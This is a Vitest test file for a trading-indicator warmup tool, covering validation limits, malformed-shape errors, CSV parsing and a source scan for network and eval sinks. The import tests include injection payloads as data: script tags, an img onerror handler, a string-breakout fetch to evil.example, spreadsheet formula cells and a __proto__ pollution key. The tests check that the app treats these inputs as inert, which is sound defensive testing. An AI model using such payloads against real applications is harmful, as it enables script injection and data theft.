// Spec-matrix gap tests (P051-T010): IMPLEMENTATION_PLAN section 9.3
// structural and safety coverage that the earlier task suites do not
// already pin down. The full section 9.1/9.2/9.3 mapping table lives
// in docs/TEST_PLAN.md; this file covers:
//
//   - over-limit inputs at every LIMITS boundary (indicators,
//     minHistoryBars, total bars) plus non-finite / fractional /
//     negative period and minHistoryBars values;
//   - non-number closes beyond the JSON fixtures (null, string,
//     boolean, array, object) and -Infinity;
//   - imported content is data, never instructions: script-like
//     text in ids/timeframes/CSV cells is treated as an opaque
//     label or rejected as an invalid number, `__proto__` keys do
//     not pollute Object.prototype, and no import path executes
//     anything;
//   - source scan: no telemetry endpoints, no CDN or external URL
//     literals, no localStorage/IndexedDB/sessionStorage, no
//     fetch/XHR/WebSocket/EventSource/sendBeacon, no eval/Function
//     constructor, no innerHTML sinks anywhere under src/ (and no
//     external resources in index.html). Allowed exceptions: none
//     at the time of writing; any future exception must be added
//     to ALLOWED_URL_LITERALS with a justification in TEST_PLAN.md.

import { createHash } from "node:crypto";
import { readFileSync, readdirSync, statSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import { analyzeWarmup } from "../../src/core/analyze";
import { sha256Hex } from "../../src/core/report";
import type { RawWarmupInput } from "../../src/core/types";
import { LIMITS, validateInput } from "../../src/core/validate";
import { parseSeriesCsv } from "../../src/io/csv";
import { exportReport, parseInputJson } from "../../src/io/json";

const repoRoot = join(dirname(fileURLToPath(import.meta.url)), "..", "..");

function validRaw(): RawWarmupInput {
  const bars = Array.from({ length: 12 }, (_, i) => {
    const open = new Date(Date.UTC(2026, 0, 5, 9, 30) + i * 30 * 60_000);
    const close = new Date(open.getTime() + 30 * 60_000);
    return {
      openAt: open.toISOString(),
      closeAt: close.toISOString(),
      close: 100 + i,
    };
  });
  return {
    schema: "warmupmap.spec/1",
    baseSeriesId: "base",
    evaluation: {
      start: "2026-01-05T09:30:00Z",
      end: "2026-01-05T15:30:00Z",
    },
    series: [{ id: "base", timeframe: "30m", bars }],
    indicators: [
      {
        id: "sma-3",
        kind: "SMA",
        input: { seriesId: "base", field: "close" },
        period: 3,
      },
    ],
    strategy: {
      requiredIndicators: ["sma-3"],
      signalTiming: "bar_close",
      executionTiming: "next_bar_open",
    },
  };
}

function codesOf(raw: unknown): string[] {
  return validateInput(raw).errors.map((e) => e.code);
}

// ---------------------------------------------------------------------------
// Section 9.3: over-limit inputs and out-of-range numbers.
// ---------------------------------------------------------------------------

describe("9.3 limits: every LIMITS boundary is enforced", () => {
  it("accepts the unmodified valid input (control)", () => {
    expect(validateInput(validRaw()).ok).toBe(true);
  });

  it(`rejects ${LIMITS.maxIndicators + 1} indicators with LIMIT_EXCEEDED`, () => {
    const raw = validRaw();
    raw.indicators = Array.from({ length: LIMITS.maxIndicators + 1 }, (_, i) => ({
      id: `ind-${i}`,
      kind: "SMA" as const,
      input: { seriesId: "base", field: "close" as const },
      period: 2,
    }));
    raw.strategy.requiredIndicators = ["ind-0"];
    const result = validateInput(raw);
    expect(result.ok).toBe(false);
    expect(result.errors.some((e) => e.code === "LIMIT_EXCEEDED" && e.path === "indicators")).toBe(true);
  });

  it("rejects minHistoryBars above the limit with LIMIT_EXCEEDED", () => {
    const raw = validRaw();
    (raw.indicators[0] as { minHistoryBars?: number }).minHistoryBars =
      LIMITS.maxMinHistoryBars + 1;
    expect(codesOf(raw)).toContain("LIMIT_EXCEEDED");
  });

  it(
    "rejects a total bar count above maxTotalBars with LIMIT_EXCEEDED",
    () => {
      // 3 series x 200,000 bars = 600,000 > 500,000. Bars are
      // generated properly increasing so the total-limit error is
      // the one under test.
      const makeBars = (count: number) =>
        Array.from({ length: count }, (_, i) => {
          const openMs = Date.UTC(2026, 0, 5) + i * 60_000;
          return {
            openAt: new Date(openMs).toISOString(),
            closeAt: new Date(openMs + 60_000).toISOString(),
            close: 1,
          };
        });
      const raw = validRaw();
      raw.series = [0, 1, 2].map((s) => ({
        id: s === 0 ? "base" : `extra-${s}`,
        timeframe: "1m",
        bars: makeBars(LIMITS.maxBarsPerSeries),
      }));
      const result = validateInput(raw);
      expect(result.ok).toBe(false);
      expect(
        result.errors.some((e) => e.code === "LIMIT_EXCEEDED" && e.path === "series"),
      ).toBe(true);
    },
    60_000,
  );

  it("rejects non-finite, fractional and negative periods as INVALID_PERIOD", () => {
    for (const period of [Number.NaN, Number.POSITIVE_INFINITY, -3, 2.5]) {
      const raw = validRaw();
      (raw.indicators[0] as { period: number }).period = period;
      expect(codesOf(raw), `period=${period}`).toContain("INVALID_PERIOD");
    }
  });

  it("rejects non-finite, fractional, zero and negative minHistoryBars", () => {
    for (const mhb of [Number.NaN, Number.POSITIVE_INFINITY, 0, -1, 3.5]) {
      const raw = validRaw();
      (raw.indicators[0] as { minHistoryBars?: number }).minHistoryBars = mhb;
      expect(codesOf(raw), `minHistoryBars=${mhb}`).toContain("INVALID_PERIOD");
    }
  });

  it("rejects unparseable and non-string times as INVALID_TIME", () => {
    for (const openAt of ["not-a-time", "2026-13-45T99:99:99Z", 1_700_000_000_000, null]) {
      const raw = validRaw();
      (raw.series[0]?.bars[0] as { openAt: unknown }).openAt = openAt;
      const result = validateInput(raw);
      expect(result.ok, `openAt=${JSON.stringify(openAt)}`).toBe(false);
      expect(
        result.errors.some((e) => e.code === "INVALID_TIME" && e.path.includes("bars[0].openAt")),
      ).toBe(true);
    }
  });

  it("rejects every non-number close shape as INVALID_CLOSE", () => {
    for (const close of [null, "12.5", true, [], {}, Number.NEGATIVE_INFINITY]) {
      const raw = validRaw();
      (raw.series[0]?.bars[0] as { close: unknown }).close = close;
      const result = validateInput(raw);
      expect(result.ok, `close=${JSON.stringify(close)}`).toBe(false);
      expect(
        result.errors.some((e) => e.code === "INVALID_CLOSE" && e.path.includes("bars[0].close")),
      ).toBe(true);
    }
  });
});

// ---------------------------------------------------------------------------
// Section 9.3: structurally malformed shapes are rejected with
// locatable errors (never a throw, never a silent default). These
// pin the INVALID_TYPE branches of validate.ts / csv.ts that the
// fixture-driven suites do not reach.
// ---------------------------------------------------------------------------

describe("9.3 structure: malformed shapes rejected with locatable errors", () => {
  const mutations: Array<{
    name: string;
    mutate: (raw: Record<string, unknown>) => void;
    code: string;
    pathIncludes: string;
  }> = [
    { name: "evaluation is not an object", mutate: (r) => { r.evaluation = 42; }, code: "INVALID_TYPE", pathIncludes: "evaluation" },
    { name: "series is not an array", mutate: (r) => { r.series = {}; }, code: "INVALID_TYPE", pathIncludes: "series" },
    { name: "series list is empty", mutate: (r) => { r.series = []; }, code: "EMPTY_SERIES_LIST", pathIncludes: "series" },
    { name: "series entry is not an object", mutate: (r) => { (r.series as unknown[])[0] = "x"; }, code: "INVALID_TYPE", pathIncludes: "series[0]" },
    { name: "series id is empty", mutate: (r) => { ((r.series as Record<string, unknown>[])[0] as Record<string, unknown>).id = ""; }, code: "INVALID_TYPE", pathIncludes: "series[0].id" },
    { name: "series timeframe is empty", mutate: (r) => { ((r.series as Record<string, unknown>[])[0] as Record<string, unknown>).timeframe = ""; }, code: "INVALID_TYPE", pathIncludes: "timeframe" },
    { name: "bars is not an array", mutate: (r) => { ((r.series as Record<string, unknown>[])[0] as Record<string, unknown>).bars = 7; }, code: "INVALID_TYPE", pathIncludes: "bars" },
    { name: "bar entry is not an object", mutate: (r) => { (((r.series as Record<string, unknown>[])[0] as Record<string, unknown>).bars as unknown[])[0] = null; }, code: "INVALID_TYPE", pathIncludes: "bars[0]" },
    { name: "baseSeriesId is not a string", mutate: (r) => { r.baseSeriesId = 9; }, code: "INVALID_TYPE", pathIncludes: "baseSeriesId" },
    { name: "indicators is not an array", mutate: (r) => { r.indicators = "sma"; }, code: "INVALID_TYPE", pathIncludes: "indicators" },
    { name: "indicator entry is not an object", mutate: (r) => { (r.indicators as unknown[])[0] = 3; }, code: "INVALID_TYPE", pathIncludes: "indicators[0]" },
    { name: "indicator id is empty", mutate: (r) => { ((r.indicators as Record<string, unknown>[])[0] as Record<string, unknown>).id = ""; }, code: "INVALID_TYPE", pathIncludes: "indicators[0].id" },
    { name: "declared timeframe is not a string", mutate: (r) => { ((r.indicators as Record<string, unknown>[])[0] as Record<string, unknown>).timeframe = 5; }, code: "INVALID_TYPE", pathIncludes: "timeframe" },
    { name: "indicator input is not an object", mutate: (r) => { ((r.indicators as Record<string, unknown>[])[0] as Record<string, unknown>).input = "base"; }, code: "INVALID_TYPE", pathIncludes: "input" },
    { name: "input references both series and node", mutate: (r) => { ((r.indicators as Record<string, unknown>[])[0] as Record<string, unknown>).input = { seriesId: "base", field: "close", nodeId: "sma-3" }; }, code: "INVALID_TYPE", pathIncludes: "input" },
    { name: "input references neither series nor node", mutate: (r) => { ((r.indicators as Record<string, unknown>[])[0] as Record<string, unknown>).input = {}; }, code: "INVALID_TYPE", pathIncludes: "input" },
    { name: "input seriesId is empty", mutate: (r) => { ((r.indicators as Record<string, unknown>[])[0] as Record<string, unknown>).input = { seriesId: "", field: "close" }; }, code: "INVALID_TYPE", pathIncludes: "input.seriesId" },
    { name: "input nodeId is empty", mutate: (r) => { ((r.indicators as Record<string, unknown>[])[0] as Record<string, unknown>).input = { nodeId: "" }; }, code: "INVALID_TYPE", pathIncludes: "input.nodeId" },
    { name: "strategy is not an object", mutate: (r) => { r.strategy = null; }, code: "INVALID_TYPE", pathIncludes: "strategy" },
    { name: "requiredIndicators is not an array", mutate: (r) => { (r.strategy as Record<string, unknown>).requiredIndicators = "sma-3"; }, code: "INVALID_TYPE", pathIncludes: "requiredIndicators" },
    { name: "required entry is not a string", mutate: (r) => { (r.strategy as Record<string, unknown>).requiredIndicators = [7]; }, code: "INVALID_TYPE", pathIncludes: "requiredIndicators[0]" },
  ];

  for (const m of mutations) {
    it(`rejects: ${m.name}`, () => {
      const raw = JSON.parse(JSON.stringify(validRaw())) as Record<string, unknown>;
      m.mutate(raw);
      const result = validateInput(raw);
      expect(result.ok).toBe(false);
      expect(result.input).toBeUndefined();
      const hit = result.errors.find((e) => e.code === m.code);
      expect(hit, `expected ${m.code}, got ${JSON.stringify(result.errors)}`).toBeDefined();
      expect(hit?.path).toContain(m.pathIncludes);
    });
  }

  it("CSV: quoted fields with escaped quotes parse as data", () => {
    const text =
      "open_at,close_at,available_at,close\n" +
      '"2026-01-05T09:30:00Z","2026-01-05T10:00:00Z","2026-01-05T10:00:00Z","101.5"\n';
    const result = parseSeriesCsv(text, { seriesId: "base", timeframe: "30m" });
    expect(result.ok).toBe(true);
    expect(result.series?.bars[0]?.close).toBe(101.5);
  });

  it("CSV: unterminated quoted field -> CSV_PARSE at its line", () => {
    const text =
      "open_at,close_at,available_at,close\n" +
      '"2026-01-05T09:30:00Z,2026-01-05T10:00:00Z,2026-01-05T10:00:00Z,101.5\n';
    const result = parseSeriesCsv(text, { seriesId: "base", timeframe: "30m" });
    expect(result.ok).toBe(false);
    expect(result.errors.some((e) => e.code === "CSV_PARSE" && e.path.includes("2"))).toBe(true);
  });

  it("CSV: character after a quoted field -> CSV_PARSE", () => {
    const text =
      "open_at,close_at,available_at,close\n" +
      '"2026-01-05T09:30:00Z"x,2026-01-05T10:00:00Z,2026-01-05T10:00:00Z,101.5\n';
    const result = parseSeriesCsv(text, { seriesId: "base", timeframe: "30m" });
    expect(result.ok).toBe(false);
    expect(result.errors.some((e) => e.code === "CSV_PARSE")).toBe(true);
  });

  it("CSV: empty seriesId/timeframe arguments -> INVALID_ARGUMENT", () => {
    const text = "open_at,close_at,available_at,close\n";
    const badId = parseSeriesCsv(text, { seriesId: "", timeframe: "30m" });
    expect(badId.ok).toBe(false);
    expect(badId.errors.some((e) => e.code === "INVALID_ARGUMENT" && e.path === "seriesId")).toBe(true);
    const badTf = parseSeriesCsv(text, { seriesId: "base", timeframe: "" });
    expect(badTf.ok).toBe(false);
    expect(badTf.errors.some((e) => e.code === "INVALID_ARGUMENT" && e.path === "timeframe")).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// Section 9.3: imported content is data, never instructions.
// ---------------------------------------------------------------------------

describe("9.3 imports: script-like content stays inert data", () => {
  it("script-like ids/timeframes validate as opaque labels and analyze normally", () => {
    const raw = validRaw();
    const scripty = `<script>globalThis.__warmupmapPwned = true</script>`;
    (raw.series[0] as { timeframe: string }).timeframe = scripty;
    (raw.indicators[0] as { id: string }).id = `x";fetch("http://evil.example")//`;
    raw.strategy.requiredIndicators = [`x";fetch("http://evil.example")//`];

    const result = validateInput(raw);
    expect(result.ok).toBe(true);
    const report = analyzeWarmup(result.input as NonNullable<typeof result.input>);
    expect(report.status).toBe("READY");
    // The label round-trips as data in the exported report...
    const exported = exportReport(report);
    expect(exported).toContain("script");
    expect(JSON.parse(exported).indicatorResults[0].timeframe).toBe(scripty);
    // ...and nothing executed.
    expect((globalThis as Record<string, unknown>).__warmupmapPwned).toBeUndefined();
  });

  it("a __proto__ key in imported JSON is rejected and pollutes nothing", () => {
    const text = JSON.stringify(validRaw()).replace(
      '"schema"',
      '"__proto__":{"warmupmapPolluted":true},"schema"',
    );
    const parsed = parseInputJson(text);
    expect(parsed.ok).toBe(false);
    expect(parsed.errors.some((e) => e.code === "UNSUPPORTED_FIELD")).toBe(true);
    expect(({} as Record<string, unknown>).warmupmapPolluted).toBeUndefined();
    expect((Object.prototype as Record<string, unknown>).warmupmapPolluted).toBeUndefined();
  });

  it("CSV formula/script cells in close are invalid numbers, never evaluated", () => {
    const header = "open_at,close_at,available_at,close\n";
    const row = (close: string) =>
      `2026-01-05T09:30:00Z,2026-01-05T10:00:00Z,2026-01-05T10:00:00Z,${close}\n`;
    for (const cell of ["=2+5", "+2+5", "<script>alert(1)</script>", "1e999", "0x10"]) {
      const result = parseSeriesCsv(header + row(cell), {
        seriesId: "base",
        timeframe: "30m",
      });
      expect(result.ok, `cell=${cell}`).toBe(false);
      expect(result.errors.some((e) => e.code === "CSV_INVALID_NUMBER")).toBe(true);
    }
  });

  it("CSV timeframe labels with script text are kept as plain labels", () => {
    const text =
      "open_at,close_at,available_at,close\n" +
      "2026-01-05T09:30:00Z,2026-01-05T10:00:00Z,2026-01-05T10:00:00Z,101.5\n" +
      "2026-01-05T10:00:00Z,2026-01-05T10:30:00Z,2026-01-05T10:30:00Z,102.5\n";
    const label = `<img src=x onerror="globalThis.__warmupmapPwned=true">`;
    const result = parseSeriesCsv(text, { seriesId: "base", timeframe: label });
    expect(result.ok).toBe(true);
    expect(result.series?.timeframe).toBe(label);
    expect((globalThis as Record<string, unknown>).__warmupmapPwned).toBeUndefined();
  });
});

describe("digest encoding: UTF-8 edge cases match node:crypto", () => {
  it("lone surrogates encode as U+FFFD; 2/3/4-byte sequences agree", () => {
    const samples = [
      "\uD800", // lone high surrogate
      "\uDC00x\uD83D", // lone low + trailing lone high
      "café", // 2-byte
      "中文标签", // 3-byte
      "📈", // 4-byte (surrogate pair)
      `label\uD800mid`,
    ];
    for (const s of samples) {
      expect(sha256Hex(s)).toBe(createHash("sha256").update(s, "utf8").digest("hex"));
    }
  });
});

// ---------------------------------------------------------------------------
// Section 9.3: source scan for telemetry / persistence / network sinks.
// ---------------------------------------------------------------------------

const ALLOWED_URL_LITERALS: string[] = [
  // No exceptions at P051-T010. Any future entry needs a written
  // justification in docs/TEST_PLAN.md and must not be a network
  // endpoint (e.g. an XML namespace identifier is not fetched).
];

function collectSourceFiles(dir: string): string[] {
  const out: string[] = [];
  for (const entry of readdirSync(dir)) {
    const path = join(dir, entry);
    if (statSync(path).isDirectory()) {
      out.push(...collectSourceFiles(path));
    } else if (/\.(ts|tsx|css|html)$/.test(entry)) {
      out.push(path);
    }
  }
  return out;
}

describe("9.3 source scan: no telemetry, persistence or network sinks in src/", () => {
  const files = collectSourceFiles(join(repoRoot, "src"));
  const sources = files.map((path) => ({
    path: path.slice(repoRoot.length + 1),
    text: readFileSync(path, "utf8"),
  }));

  it("scans a non-trivial source tree (control)", () => {
    expect(files.length).toBeGreaterThan(10);
  });

  it("contains no localStorage / sessionStorage / IndexedDB usage", () => {
    for (const { path, text } of sources) {
      expect(text, path).not.toMatch(/\blocalStorage\b/);
      expect(text, path).not.toMatch(/\bsessionStorage\b/);
      expect(text, path).not.toMatch(/\bindexedDB\b/);
      expect(text, path).not.toMatch(/\bIndexedDB\b/);
    }
  });

  it("contains no network APIs (fetch/XHR/WebSocket/EventSource/sendBeacon)", () => {
    for (const { path, text } of sources) {
      expect(text, path).not.toMatch(/\bfetch\s*\(/);
      expect(text, path).not.toMatch(/\bXMLHttpRequest\b/);
      expect(text, path).not.toMatch(/\bWebSocket\b/);
      expect(text, path).not.toMatch(/\bEventSource\b/);
      expect(text, path).not.toMatch(/\bsendBeacon\b/);
    }
  });

  it("contains no code-execution or HTML-injection sinks", () => {
    for (const { path, text } of sources) {
      expect(text, path).not.toMatch(/\beval\s*\(/);
      expect(text, path).not.toMatch(/\bnew\s+Function\s*\(/);
      expect(text, path).not.toMatch(/\binnerHTML\b/);
      expect(text, path).not.toMatch(/\bdangerouslySetInnerHTML\b/);
      expect(text, path).not.toMatch(/\bdocument\.write\b/);
    }
  });

  it("contains no external URL literals (no CDN, no telemetry endpoints)", () => {
    for (const { path, text } of sources) {
      const urls = text.match(/https?:\/\/[^\s"'`)<]+/g) ?? [];
      for (const url of urls) {
        expect(
          ALLOWED_URL_LITERALS.includes(url),
          `${path} contains non-allowlisted URL literal ${url}`,
        ).toBe(true);
      }
    }
  });

  it("index.html loads only the local module entry (no CDN scripts/styles)", () => {
    const html = readFileSync(join(repoRoot, "index.html"), "utf8");
    expect(html).not.toMatch(/https?:\/\//);
    expect(html).not.toMatch(/<link[^>]+href=/);
    const scripts = html.match(/<script[^>]*>/g) ?? [];
    for (const tag of scripts) {
      expect(tag).toContain('src="/src/main.tsx"');
    }
  });

  it("runtime dependencies are exactly react and react-dom (no telemetry packages)", () => {
    const pkg = JSON.parse(readFileSync(join(repoRoot, "package.json"), "utf8")) as {
      dependencies: Record<string, string>;
    };
    expect(Object.keys(pkg.dependencies).sort()).toEqual(["react", "react-dom"]);
  });
});
